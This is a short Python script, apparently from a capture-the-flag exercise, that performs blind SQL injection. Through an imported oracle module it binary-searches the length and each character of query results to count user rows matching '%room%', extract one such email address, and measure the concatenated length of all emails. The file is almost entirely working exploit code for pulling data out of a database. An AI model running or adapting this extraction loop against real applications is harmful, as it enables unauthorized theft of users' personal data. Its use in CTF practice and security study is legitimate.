import sys,time
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
import sqli_blind as S
def o(c):
    r=S.oracle(c); time.sleep(0.5); return r
def integer(expr, lo=0, hi=1000):
    while lo<hi:
        mid=(lo+hi)//2
        if o(f"({expr})>{mid}"): lo=mid+1
        else: hi=mid
    return lo
def extract(expr, maxlen=200):
    L=integer(f"length({expr})",0,maxlen)
    print("len",L,flush=True)
    out=[]
    for i in range(1,L+1):
        lo,hi=32,126
        while lo<hi:
            mid=(lo+hi)//2
            if o(f"unicode(substr({expr},{i},1))>{mid}"): lo=mid+1
            else: hi=mid
        out.append(chr(lo)); print(i,repr(''.join(out)),flush=True)
    return ''.join(out)
n=integer("SELECT count(*) FROM users WHERE email LIKE '%room%'",0,50)
print("rows with room:",n,flush=True)
e=extract("(SELECT email FROM users WHERE email LIKE '%room%' ORDER BY email LIMIT 1)")
print("ROOM EMAIL:",repr(e),flush=True)
# also list length of group_concat of all emails
print("group_concat len:", integer("SELECT length(group_concat(email,'|')) FROM users",0,2000), flush=True)
